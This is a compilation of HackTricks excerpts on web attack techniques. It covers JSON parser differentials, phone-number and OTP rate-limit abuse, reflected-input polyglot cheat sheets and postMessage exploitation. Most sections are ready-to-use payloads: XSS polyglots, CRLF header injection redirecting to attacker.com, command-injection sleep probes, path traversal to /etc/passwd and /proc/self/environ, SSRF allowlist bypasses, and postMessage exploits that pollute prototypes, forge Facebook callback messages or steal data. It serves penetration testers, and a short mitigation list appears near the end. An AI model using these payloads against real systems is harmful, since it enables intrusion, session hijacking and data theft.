## Duplicate keys

```ini
obj = {"test": "user", "test": "admin"}
```

The front-end might believe the first ocurrence while the backend uses the second ocurrence of the key.

> Source: HackTricks

---

## Float and Integer

The number

```undefined
999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999
```

can be decoded to multiple representations, including:

```undefined
999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999 9.999999999999999e95 1E+96 0 9223372036854775807
```

These differing numeric representations can create parser inconsistencies.

> Source: HackTricks

---

## Key Collision: Character Truncation and Comments

Certain characters aren't going to be correctly interpreted by the frontend but the backend will interpret them and use those keys, this could be useful to **bypass certain restrictions**:

```json
{"test": 1, "test\[raw \x0d byte]": 2} {"test": 1, "test\ud800": 2} {"test": 1, "test"": 2} {"test": 1, "te\st": 2}
```

Note how in these cases the front end might think that `test == 1` and the backend will think that `test == 2`. This can also by used to bypass value restrictions like:

```json
{"role": "administrator\[raw \x0d byte]"} {"role":"administrator\ud800"} {"role": "administrator""} {"role": "admini\strator"}
```

> Source: HackTricks

---

## Phone Number Injections

Applications often treat a phone number as a simple string even though a `tel` URI may contain semicolon-delimited parameters such as `ext`, `isub`, and `phone-context`. If an application accepts these suffixes but different components validate, store, render, or forward them inconsistently, the suffix may reach an injection sink or bypass controls based on exact string comparison. Test for XSS, SQL injection, SSRF, parser discrepancies, and downstream telephony issues only where the application's data flow makes the corresponding sink plausible. <figure><img src="../images/image (461).png" alt="Structure of a telephone URI with a global or local number and optional parameters"><figcaption>Telephone URI structure and common optional parameters.</figcaption></figure> <figure><img src="../images/image (941).png" alt="Examples of malicious phone-number parameters targeting XSS, SSRF, OTP rate limits, and telephony parsers"><figcaption>Potential issues caused by inconsistent handling of phone-number parameters.</figcaption></figure>

> Source: HackTricks

---

## OTP Rate-Limit Bypass

If a rate limiter keys attempts by the exact submitted string but the delivery provider normalizes multiple parameterized values to the same destination, an attacker may rotate suffixes to obtain separate attempt counters for one account. The figure illustrates the concept with changing `ext` values; successful exploitation depends on the application's and provider's normalization behavior. <figure><img src="../images/image (116).png" alt="OTP spraying example that rotates telephone URI extension values to obtain separate rate-limit counters"><figcaption>Conceptual OTP spraying through inconsistent phone-number normalization.</figcaption></figure>

> Source: HackTricks

---

## Reflecting Techniques - PoCs and Polygloths CheatSheet

These PoCs and polyglots give testers a fast **summary** of vulnerabilities to check when **input is reflected in a response**. The collection draws on the linked HackTricks technique pages and established payload/testing collections. > [!WARNING] > This **cheat sheet is not a comprehensive test suite**. Follow the linked vulnerability page for prerequisites, context-specific payloads, and validation guidance. > [!CAUTION] > It omits `Content-Type`-dependent injections such as XXE and database-specific injections, because those tests depend heavily on the request format, backend technology, and query structure.

> Source: HackTricks

---

## Polyglots list

```python [7*7] 1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} /*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/ %0d%0aLocation:%20http://attacker.com %3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E %3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E %0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E <h1>THIS IS AN INJECTED TITLE </h1> /etc/passwd ../../../../../../etc/hosts ..\..\..\..\..\..\etc/hosts /etc/hostname ../../../../../../etc/hosts C:/windows/system32/drivers/etc/hosts ../../../../../../windows/system32/drivers/etc/hosts ..\..\..\..\..\..\windows/system32/drivers/etc/hosts http://asdasdasdasd.burpcollab.com/mal.php \\asdasdasdasd.burpcollab.com/mal.php www.whitelisted.com www.whitelisted.com.evil.com https://google.com //google.com javascript:alert(1) (\\w*)+$ ([a-zA-Z]+)*$ ((a+)+)+$ <esi:include …
```

> Source: HackTricks

---

## Polygloths

```html javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*&lt;svg/*/onload=alert()//> -->'"/></sCript>" ontoggle=(co\u006efirm)``> jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e ">><marquee><img src=x onerror=confirm(1)></marquee>" ></plaintext\></|\><plaintext/onmouseover=prompt(1) ><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/index.html) type=submit>'-->" ></script><script>alert(1)</script>"><img/id="confirm( 1)"/alt="/"src="/"onerror=eval(id&%23x29;>'"><img src="http: //i.imgur.com/P8mL8.jpg"> " onclick=alert(1)//<button ‘ onclick=alert(1)//> */ alert(1)// ';alert(String.fromCharCode(88,83,83))//';alert(String. fromCharCode(88,83,83))//";alert(String.fromCharCode (88,83,83))//";alert(String.fromCharCode(88,83,83))//-- ></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83)) </SCRIPT> javascript://'/</title></style></textarea></script>-->*/alert()/* javascript://--></script></title></style>"/</textarea>*/<alert()/*' onclick=alert()//>a …
```

> Source: HackTricks

---

## Basic Tests

```bash
%0d%0aLocation:%20http://attacker.com %3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E %3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E %0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
```

> Source: HackTricks

---

## Polygloths

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} /*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

> Source: HackTricks

---

## Basic Tests

```bash
/etc/passwd ../../../../../../etc/hosts ..\..\..\..\..\..\etc/hosts /etc/hostname ../../../../../../etc/hosts C:/windows/system32/drivers/etc/hosts ../../../../../../windows/system32/drivers/etc/hosts ..\..\..\..\..\..\windows/system32/drivers/etc/hosts http://asdasdasdasd.burpcollab.com/mal.php \\asdasdasdasd.burpcollab.com/mal.php
```

> Source: HackTricks

---

## Basic Tests

```bash
www.whitelisted.com www.whitelisted.com.evil.com https://google.com //google.com javascript:alert(1)
```

> Source: HackTricks

---

## Basic Tests

```html
<esi:include src=http://attacker.com/> x=<esi:assign name="var1" value="'cript'"/><s<esi:vars name="$(var1)"/>>alert(/Chrome%20XSS%20filter%20bypass/);</s<esi:vars name="$(var1)"/>>
```

> Source: HackTricks

---

## Polygloths

```html
<esi:include src=http://attacker.com/>x=<esi:assign name="var1" value="'cript'"/><s<esi:vars name="$(var1)"/>>alert(/Chrome%20XSS%20filter%20bypass/);</s<esi:vars name="$(var1)"/>>
```

> Source: HackTricks

---

## Web Vulns List

Quick list of **shotgun payloads** and **differential probes** to throw at reflected input before pivoting into the dedicated page for each bug class.

> Source: HackTricks

---

## Extra differential probes worth trying

These are useful when the reflection looks boring but you suspect **parser differences**, **normalization**, or **cross-component decoding mismatches**.

> Source: HackTricks

---

## Client-side path traversal / JSON gadget probes

Use these when user-controlled route params, uploaded metadata, or stored JSON blobs are later concatenated into `fetch()` / XHR paths.

```text
../../admin/users ..%2f..%2fadmin/users ..;/..;/admin/users ../../../v1/token.css {"aaa":"WEBP","_id":"../../../../CSPT?"}
```

- Dot-segment variants are good canaries for **CSPT / OSRF** when the frontend builds same-origin API paths and automatically reuses cookies or auth headers. - `../../../v1/token.css` is a quick probe for **CSPT ➜ cache deception** chains where a CDN caches static-looking suffixes but the origin still returns authenticated JSON. - The JSON snippet is a practical **JSON/WEBP polyglot-style gadget**: useful when a frontend later calls `JSON.parse()` on uploaded content but the upload path performs naive `image/webp` magic-byte validation. - For the full exploitation workflow, continue in [Client Side Path Traversal](../client-side-path-traversal.md) and [Cache Poisoning and Cache Deception](../cache-deception/README.md).

> Source: HackTricks

---

## Content-Type / body-parser differential canaries

A WAF, gateway and framework may select different body parsers or recover differently from malformed input. Start with a harmless marker and replay the same logical field as `application/x-www-form-urlencoded`, JSON and multipart; acceptance of an unexpected encoding expands the parser-differential attack surface. Recent differential fuzzing found exploitable disagreements in JSON, XML and multipart handling across major WAF/framework combinations. A raw NUL adjacent to a JSON member name is a compact parse-error/fail-open canary (send byte `00`, not the four printable characters `\x00`):

```http
Content-Type: application/json {"probe"\x00:"CANARY"}
```

For multipart, test duplicate/ambiguous boundary parameters while keeping the body benign:

```http
Content-Type: multipart/form-data; boundary="x",boundary=y --y Content-Disposition: form-data; name="probe" CANARY --y--
```

- Compare the response with a valid baseline and verify server-side state or an echo endpoint; `200 OK` alone does not prove the backend extracted the field. - Also try omitting `Content-Type`, changing a form-urlencoded request to multipart, RFC 2231 continuations such as `boundary*0=` / `boundary*1=`, and …

> Source: HackTricks

---

## Cookie / prefix confusion probes

When you control a subdomain, have XSS in a sibling subdomain, or can inject cookies indirectly, test parser differences between the browser and the backend.

```javascript
document.cookie = `${String.fromCodePoint(0x2000)}__Host-name=injected; Domain=.example.com; Path=/;`; document.cookie = `$Version=1,__Host-name=injected; Path=/anything; Domain=.example.com;`;
```

- Leading Unicode whitespace may bypass the browser prefix check but normalize to `__Host-name` server-side. - Legacy `$Version=1` parsing can make some Java stacks split a single cookie string into multiple logical cookies. - If you have response splitting, header injection, or a proxy that lets you shape a raw `Cookie:` header, also test spaces / tabs around `=` together with `$Version=1` because some legacy parsers will still recognize the injected pair even when brittle filters do not. - If either works, continue in [Cookies Hacking](../hacking-with-cookies/README.md).

> Source: HackTricks

---

## Desync / parser-differential canaries

Use these to quickly check whether the front-end and back-end disagree on header parsing before moving to the full desync methodology.

```http
Host : attacker.tld Content-Length: 7 GET /404 HTTP/1.1 X: Y TRACE / HTTP/1.1 X-Reflect: <script>alert(1)</script>
```

- `Host :` vs `Host:` can expose hidden/visible parsing differences. - Multiline `Content-Length` is a classic `0.CL` canary. - If `TRACE` reaches the backend, it can become a reflection gadget during desync exploitation. - For the full workflow, continue in [HTTP Request Smuggling / HTTP Desync Attack](../http-request-smuggling/README.md).

> Source: HackTricks

---

## Error-based and blind SSTI / code-injection probes

A rendered arithmetic probe can miss an injection when the result is not returned. The generic expression below is designed to reach runtime evaluation and deliberately raise an error across several common language and template contexts; compare it with a numeric baseline and do **not** count a syntax error alone as proof of SSTI. A reflected exception may also reveal the engine, while a stable error/non-error response difference can become a blind oracle.

```text
1337 (1/0).zxy.zxy
```

After identifying the delimiters, confirm a blind error oracle with a minimally different true/false pair. For example, in a Jinja-like expression context:

```jinja

```

- The first expression should render normally; the second should divide by zero. Compare status, body length, headers, final URL and response time over several alternating requests. - Repeat with a second independent pair and cache-busting value. This helps reject false positives caused by WAF signatures, unstable upstreams or cached error pages. - Once the engine is known, pivot to [SSTI (Server Side Template Injection)](../ssti-server-side-template-injection/README.md) rather than treating this canary as a universal exploit …

> Source: HackTricks

---

## Modern XSS-only probes

```html
<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='1' onerror='alert(1)' /></svg>#x" />
```

This browser-dependent probe is handy when classic `img/onerror` payloads fail but SVG elements or `data:` URLs survive filtering. Run it in an isolated test profile and confirm support in the target browser before treating a filtered reflection as exploitable.

> Source: HackTricks

---

## URL parser discrepancy probes (Open Redirect / SSRF allowlists)

Useful when a backend validates the URL with one parser but the browser, proxy, framework, or downstream client resolves it differently.

```text
<allowed>[@<attacker> <allowed>:443\@<attacker> [::1]@[::1]@<attacker> <attacker>%09<allowed> <attacker>%0d%0a<allowed> <attacker>%E2%80%A8<allowed> <attacker>%E2%80%A9<allowed>
```

- `[` in the userinfo segment has been particularly useful against Spring-based validation logic. - Tab / CRLF separators are still worth testing when allowlists or regexes are applied before a second parser consumes the URL. - `%E2%80%A8` / `%E2%80%A9` (Unicode line / paragraph separators) are useful when a validator applies a multiline regex such as `^allowed$` before a later parser consumes the hostname. - For a bigger list, continue in [URL Format Bypass](../ssrf-server-side-request-forgery/url-format-bypass.md).

> Source: HackTricks

---

## Unicode / normalization probes

If the app strips dangerous ASCII first and normalizes later, Unicode can turn into the dangerous character only after the filter.

```text
%e2%84%aa %ef%bc%87 %ef%bc%82
```

- `%e2%84%aa` is the **Kelvin sign** (`K`) and is a great canary to detect normalization when the application reflects back a plain `K`. - `%ef%bc%87` / `%ef%bc%82` are fullwidth quote variants that can become `'` / `"` after NFKC/NFKD normalization. - If these mutate, continue in [Unicode Normalization](../unicode-injection/unicode-normalization.md).

> Source: HackTricks

---

## Quick shotgun payloads

```text [7*7] 1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} /*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/ %0d%0aLocation:%20http://attacker.com %3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E %3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E %0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E <h1>THIS IS AN INJECTED TITLE</h1> /etc/passwd ../../../../../../etc/hosts ..\..\..\..\..\..\etc/hosts /etc/hostname /proc/self/environ C:/windows/system32/drivers/etc/hosts ../../../../../../windows/system32/drivers/etc/hosts ..\..\..\..\..\..\windows/system32/drivers/etc/hosts http://<collaborator>/mal.php \\<collaborator>\mal.php www.whitelisted.com www.whitelisted.com.evil.com https://google.com //google.com javascript:alert(1) (\\w*)+$ ([a-zA-Z]+)*$ ((a+)+)+$ <esi:include src=http://attacker.com/>x=<esi:assign name="var1" …
```

> Source: HackTricks

---

## Send **PostMessage**

**PostMessage** uses the following function to send a message:

```bash
targetWindow.postMessage(message, targetOrigin, [transfer]); # postMessage to current page window.postMessage('{"__proto__":{"isAdmin":True}}', '*') # postMessage to an iframe with id "idframe" <iframe id="idframe" src="http://victim.com/"></iframe> document.getElementById('idframe').contentWindow.postMessage('{"__proto__":{"isAdmin":True}}', '*') # postMessage to an iframe via onload <iframe src="https://victim.com/" onload="this.contentWindow.postMessage('<script>print()</script>','*')"> # postMessage to popup win = open('URL', 'hack', 'width=800,height=300,top=500'); win.postMessage('{"__proto__":{"isAdmin":True}}', '*') # postMessage to a URL window.postMessage('{"__proto__":{"isAdmin":True}}', 'https://company.com') # postMessage to iframe inside popup win = open('URL-with-iframe-inside', 'hack', 'width=800,height=300,top=500'); ## loop until win.length == 1 (until the iframe is loaded) win[0].postMessage('{"__proto__":{"isAdmin":True}}', '*')
```

`targetOrigin` can be `'*'` or an exact origin such as `https://company.com`. With an exact origin, the browser delivers the message only if the target window …

> Source: HackTricks

---

## Attacking iframe & wildcard in **targetOrigin**

As explained in [**this archived report**](https://web.archive.org/web/20230000000000id_/https://blog.geekycat.in/google-vrp-hijacking-your-screenshots/), if a page can be **framed** (no effective `X-Frame-Options` or CSP `frame-ancestors` protection) and sends a **sensitive message** with a wildcard `targetOrigin`, an attacker may navigate the iframe to an attacker-controlled origin and receive the message there.\ Note that if the page can be iframed but the **targetOrigin** is **set to a URL and not to a wildcard**, this **trick won't work**.

```html
<html> <iframe src="https://docs.google.com/document/ID" /> <script> setTimeout(exp, 6000); //Wait 6s //Try to change the origin of the iframe each 100ms function exp(){ setInterval(function(){ window.frames[0].frame[0][2].location="https://attacker.com/exploit.html"; }, 100); } </script>
```

> Source: HackTricks

---

## Bypassing e.source

It's possible to check if the message came from the same window the script is listening in (specially interesting for **Content Scripts from browser extensions** to check if the message was sent from the same page):

```javascript
// If it’s not, return immediately. if (received_message.source !== window) { return }
```

You can force **`e.source`** of a message to be null by creating an **iframe** that **sends** the **postMessage** and is **immediately deleted**. For more information **read:**

> Source: HackTricks

---

## addEventListener exploitation — Enumeration

In order to **find event listeners** in the current page you can: - **Search** the JS code for `window.addEventListener` and `$(window).on` (_JQuery version_) - **Execute** in the developer tools console: `getEventListeners(window)` (1).png>) - **Go to** _Elements --> Event Listeners_ in the developer tools of the browser .png>) - Use a **browser extension** such as [Posta](https://github.com/benso-io/posta) or [postMessage-tracker](https://github.com/fransr/postMessage-tracker). These extensions intercept and display messages.

> Source: HackTricks

---

## Framing-protection bypass

These attacks often require placing the victim page in an `iframe`, but `X-Frame-Options` and CSP `frame-ancestors` can prevent framing.\ In those scenarios you can still use a less stealthy attack. You can open a new tab to the vulnerable web application and communicate with it:

```html
<script> var w=window.open("<url>") setTimeout(function(){w.postMessage('text here','*');}, 2000); </script>
```

> Source: HackTricks

---

## Origin check bypasses

- **Do not use `event.isTrusted` as sender authorization.** It indicates whether the browser dispatched the event rather than whether JavaScript called `dispatchEvent`; it does not prove that a `MessageEvent` came from a trusted origin or genuine user action. Validate `event.origin`, and where relevant `event.source`, instead. - The use of **`indexOf()`** for origin validation in PostMessage events may be susceptible to bypassing. An example illustrating this vulnerability is:

```javascript
"https://app-sj17.marketo.com".indexOf("https://app-sj17.ma")
```

- The **`search()`** method from `String.prototype.search()` is intended for regular expressions, not strings. Passing anything other than a regexp leads to implicit conversion to regex, making the method potentially insecure. This is because in regex, a dot (.) acts as a wildcard, allowing for bypassing of validation with specially crafted domains. For instance:

```javascript
"https://www.safedomain.com".search("www.s.fedomain.com")
```

- The **`match()`** function, similar to `search()`, processes regex. If the regex is improperly structured, it might be prone to bypassing. - The **`escapeHtml`** function is intended to …

> Source: HackTricks

---

## Origin-only trust + trusted relays

If a receiver only checks **`event.origin`** (e.g., trusts any `*.trusted.com`) you can often find a **"relay" page on that origin that echoes attacker-controlled params via `postMessage`** to a supplied `targetOrigin`/`targetWindow`. Examples include marketing/analytics gadgets that take query params and forward `{msg_type, access_token, ...}` to `opener`/`parent`. You can: - **Open the victim page in a popup/iframe that has an `opener`** so its handlers register (many pixels/SDKs only attach listeners when `window.opener` exists). - **Navigate another attacker window to the relay endpoint on the trusted origin**, populating message fields you want injected (message type, tokens, nonces). - Because the message now comes **from the trusted origin**, origin-only validation passes and you can trigger privileged behaviors (state changes, API calls, DOM writes) in the victim listener. Abuse patterns seen in the wild: - Analytics SDKs (e.g., pixel/fbevents-style) consume messages like `FACEBOOK_IWL_BOOTSTRAP`, then **call backend APIs using a token supplied in the message** and include **`location.href` / `document.referrer`** in the request body. If you supply your own token, you can …

> Source: HackTricks

---

## Predicting **`Math.random()`** callback tokens in postMessage bridges

When message validation uses a “shared secret” generated with `Math.random()` (e.g., `guid() { return "f" + (Math.random() * (1<<30)).toString(16).replace(".", "") }`) and the same helper also names plugin iframes, you can recover PRNG outputs and forge trusted messages: - **Leak PRNG outputs via `window.name`:** The SDK auto-names plugin iframes with `guid()`. If you control the top frame, iframe the victim page, then navigate the plugin iframe to your origin (e.g., `window.frames[0].frames[0].location='https://attacker.com'`) and read `window.frames[0].frames[0].name` to obtain a raw `Math.random()` output. - **Force more outputs without reloads:** Some SDKs expose a reinit path; in the FB SDK, firing `init:post` with `{xfbml:1}` forces `XFBML.parse()`, destroys/recreates the plugin iframe, and generates new names/callback IDs. Repeated reinit produces as many PRNG outputs as needed (note extra internal `Math.random()` calls for callback/iframe IDs, so solvers must skip intervening values). - **Trusted-origin delivery via parameter pollution:** If a first-party plugin endpoint reflects an unsanitized parameter into the cross-window payload (e.g., …

> Source: HackTricks

---

## Minimal forged message example

```javascript
// predictedFloat is the solver output for the next Math.random() const callback = "f" + (predictedFloat * (1 << 30)).toString(16).replace(".", "") const payload = callback + "&type=mpn.setupIconIframe&frameName=x" + "&iconSVG=%3cimg%20src%3dx%20onerror%3dalert(document.domain)%3e" const fbMsg = `https://www.facebook.com/plugins/feedback.php?api_key&channel_url=https://staticxx.facebook.com/x/connect/xd_arbiter/?version=42%23relation=parent.parent.frames[0]%26cb=${encodeURIComponent(payload)}%26origin=https://www.facebook.com` iframe.location = fbMsg // sends postMessage from facebook.com with forged callback
```

> Source: HackTricks

---

## Stealing message by modifying iframe location

If a frameable page contains another iframe, an attacker may be able to **change the child iframe's location**. If that child receives a `postMessage` sent with wildcard `targetOrigin`, navigating it to an attacker-controlled origin can expose the message:

> Source: HackTricks

---

## Stealing message sent to child by blocking the main page

In the following page you can see how you could steal a **sensitive postmessage data** sent to a **child iframe** by **blocking** the **main** page before sending the data and abusing a **XSS in the child** to **leak the data** before it's received:

> Source: HackTricks

---

## Substring scheme checks in message-to-navigation sinks

If a receiver does not validate `event.origin`, then checks only whether `event.data` **contains** `http:`/`https:` before assigning it to `location.href`, the substring check does not constrain the actual URL scheme. Start the value with `javascript:` and place the required substring after a JavaScript line comment; the browser executes the leading JavaScript URL in the receiver's origin.

```html
<iframe src="https://target.example/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"> </iframe>
```

Here, `http:` satisfies an `indexOf('http:') > -1` filter but is ignored as comment text. Exploitation requires a reference to the target window (for example, a frameable page or popup), an attacker-reachable listener, and a navigation sink that permits the `javascript:` URL.

> Source: HackTricks

---

## e.origin == window.origin bypass

When embedding a web page within a **sandboxed iframe** using %%%%%%, it's crucial to understand that the iframe's origin will be set to null. This is particularly important when dealing with **sandbox attributes** and their implications on security and functionality. By specifying **`allow-popups`** in the sandbox attribute, any popup window opened from within the iframe inherits the sandbox restrictions of its parent. This means that unless the **`allow-popups-to-escape-sandbox`** attribute is also included, the popup window's origin is similarly set to `null`, aligning with the iframe's origin. Consequently, when a popup is opened under these conditions and a message is sent from the iframe to the popup using **`postMessage`**, both the sending and receiving ends have their origins set to `null`. This situation leads to a scenario where **`e.origin == window.origin`** evaluates to true (`null == null`), because both the iframe and the popup share the same origin value of `null`. For more information **read**:

> Source: HackTricks

---

## postMessage to Prototype Pollution and/or XSS

In scenarios where the data sent through `postMessage` is executed by JS, you can **iframe** the **page** and **exploit** the **prototype pollution/XSS** sending the exploit via `postMessage`. A couple of **very good explained XSS though `postMessage`** can be found in [https://jlajara.gitlab.io/web/2020/07/17/Dom_XSS_PostMessage_2.html](https://jlajara.gitlab.io/web/2020/07/17/Dom_XSS_PostMessage_2.html) Example of an exploit to abuse **Prototype Pollution and then XSS** through a `postMessage` to an `iframe`:

```html
<html> <body> <iframe id="idframe" src="http://127.0.0.1:21501/snippets/demo-3/embed"></iframe> <script> function get_code() { document .getElementById("iframe_victim") .contentWindow.postMessage( '{"__proto__":{"editedbymod":{"username":"<img src=x onerror=\\"fetch(\'http://127.0.0.1:21501/api/invitecodes\', {credentials: \'same-origin\'}).then(response => response.json()).then(data => {alert(data[\'result\'][0][\'code\']);})\\" />"}}}', "*" ) document .getElementById("iframe_victim") .contentWindow.postMessage(JSON.stringify("refresh"), "*") } setTimeout(get_code, 2000) </script> </body> </html>
```

For **more information**: - Link to page about [**prototype …

> Source: HackTricks

---

## Blocking gadgets

The original 2022 challenge used a **loose comparison** gadget:

```javascript
window.addEventListener("message", (e) => { if (e.data == "blob loaded") { $("#previewModal").modal() } })
```

Because `==` coerces non-strings, a large `Uint8Array`/`ArrayBuffer` can make the parent spend noticeable time converting attacker-controlled data to a string:

```javascript
const buffer = new Uint8Array(1e7) victim.postMessage(buffer, "*", [buffer.buffer])
```

Passing the `ArrayBuffer` in the **transfer list** transfers ownership and detaches it from the sender instead of copying its contents. Whether this produces a useful delay in the receiver remains browser-, size-, and gadget-dependent. Recent Postviewer variants showed that **any attacker-controlled synchronous work reachable from the parent's `message` handler** can be enough. Examples worth hunting for are loops over attacker-controlled lengths or debug leftovers such as:

```javascript
window.onmessage = (e) => { if (e.data.type === "share") { for (let i = 0; i < e.data.files.length; i++) { // expensive per-file work } } if (e.data.slow) { for (let i = 0; i < e.data.slow; i++) {} } }
```

So, when auditing, don't only look for a `==` …

> Source: HackTricks

---

## Timing the race

The race window is usually only a few milliseconds, so use cheap synchronization signals before firing the slow gadget: - Poll for `win.length === 1` / `frames.length > 0` to know when the child exists. - Reuse a single popup/window across attempts to reduce navigation jitter. - Tune small `setTimeout` delays empirically for the browser/hardware being attacked. - If the victim uses wildcard `postMessage(..., "*")`, keep sending until the child payload is definitely installed.

> Source: HackTricks

---

## Challenge Solution

For this challenge, create the sandboxed iframe and use it to open `/iframe.php` in a popup. Because both compared origin strings are `null`, the attacker can send a payload that reaches the unsafe `innerHTML` assignment. The first XSS obtains `identifier` and sends a second XSS payload back to the top page, which navigates to `/iframe.php`. For the second delivery, knowing `identifier` makes `data.identifier === identifier` true and satisfies the alternate side of the flawed check even though the sender origin no longer matches. The XSS then executes in the target origin. The complete payload and timing are retained below. ```html <body> <script> f = document.createElement("iframe") // Needed flags f.sandbox = "allow-scripts allow-popups allow-top-navigation" // Second communication with /iframe.php (this is the top page relocated) // This will execute the alert in the correct origin const payload = `x=opener.top;opener.postMessage(1,'*');setTimeout(()=>{ x.postMessage({type:'render',identifier,body:'<img/src/onerror=alert(localStorage.html)>'},'*'); },1000);`.replaceAll("\n", " ") // Initial communication // Open /iframe.php in a popup, both iframes and popup will have "null" as …
```

> Source: HackTricks

---

## SOP bypass 1 (e.origin === null)

When a document is embedded in an iframe whose sandbox flags omit `allow-same-origin`, it receives an opaque origin. Its serialized origin in messaging is `null`, so `<iframe sandbox="allow-scripts" src="https://so-xss.terjanq.me/iframe.php">` can force the condition used by this challenge. If the page was **embeddable** you could bypass that protection that way (cookies might also need to be set to `SameSite=None`).

> Source: HackTricks

---

## SOP bypass 2 (window.origin === null)

When **`allow-popups`** is set, an opened popup inherits the sandbox restrictions unless `allow-popups-to-escape-sandbox` is also set. Opening the popup from this opaque-origin iframe therefore leaves the popup sandboxed with an opaque origin too.

> Source: HackTricks

---

## Iframes in SOP-2

In the [**solution**](https://github.com/project-sekai-ctf/sekaictf-2022/tree/main/web/obligatory-calc/solution) for this [**challenge**](https://github.com/project-sekai-ctf/sekaictf-2022/tree/main/web/obligatory-calc)**,** [**@Strellic\_**](https://twitter.com/Strellic_) proposes a similar method to the previous section. Let's check it. In this challenge the attacker needs to **bypass** this:

```javascript
if (e.source == window.calc.contentWindow && e.data.token == window.token) {
```

If he does, he can send a **postmessage** with HTML content that is going to be written in the page with **`innerHTML`** without sanitation (**XSS**). The way to bypass the **first check** is by making **`window.calc.contentWindow`** to **`undefined`** and **`e.source`** to **`null`**: - **`window.calc.contentWindow`** is actually **`document.getElementById("calc")`**. You can clobber **`document.getElementById`** with **`<img name=getElementById />`**. The Sanitizer API proposal discusses DOM-clobbering considerations separately from ordinary markup sanitization. - Therefore, you can clobber **`document.getElementById("calc")`** with **`<img name=getElementById />`**. Then, **`window.calc`** will …

> Source: HackTricks

---

## Null-Origin Popups (TryHackMe - Vulnerable Codes)

A recent TryHackMe task (“Vulnerable Codes”) demonstrates how OAuth popups can be hijacked when the opener lives inside a sandboxed iframe that only allows scripts and popups. The iframe forces both itself and the popup into a `"null"` origin, so handlers checking `if (origin !== window.origin) return` silently fail because `window.origin` inside the popup is also `"null"`. Even though the browser still exposes the real `location.origin`, the victim never inspects it, so attacker-controlled messages glide through.

```javascript
const frame = document.createElement('iframe'); frame.sandbox = 'allow-scripts allow-popups'; frame.srcdoc = ` <script> const pop = open('https://oauth.example/callback'); pop.postMessage({ cmd: 'getLoginCode' }, '*'); <\/script>`; document.body.appendChild(frame);
```

Takeaways for abusing that setup: - Handlers that compare `origin` with `window.origin` inside the popup can be bypassed because both evaluate to `"null"`, so forged messages look legitimate. - A sandbox that grants `allow-popups` but omits `allow-same-origin` can propagate sandbox restrictions to a popup unless `allow-popups-to-escape-sandbox` is also present. Test the actual navigation and …

> Source: HackTricks

---

## Source-nullification & frame-restriction bypasses

Industry writeups around CVE-2024-49038 highlight two reusable primitives for this page: (1) you can still interact with pages that set `X-Frame-Options: DENY` by launching them via `window.open` and posting messages once the navigation settles, and (2) you can brute-force `event.source == victimFrame` checks by removing the iframe immediately after sending a message so that the receiver only sees `null` in the handler.

```javascript
const probe = document.createElement('iframe'); probe.sandbox = 'allow-scripts'; probe.onload = () => { const victim = open('https://target-app/'); setTimeout(() => { probe.contentWindow.postMessage(payload, '*'); probe.remove(); }, 500); }; document.body.appendChild(probe);
```

Combine this with the DOM-clobbering trick above: once the receiver only sees `event.source === null`, any comparison against `window.calc.contentWindow` or similar collapses, letting you ship malicious HTML sinks through `innerHTML` again.

> Source: HackTricks

---

## Stealing `postMessage` Data by Navigating an Iframe — Mitigation

- Send sensitive messages only with an exact `targetOrigin`. - On receipt, validate both `event.origin` and, where appropriate, `event.source`. - Prevent unauthorized framing with CSP `frame-ancestors` (and `X-Frame-Options` for legacy compatibility).

> Source: HackTricks

---

## Navigating Child Frames

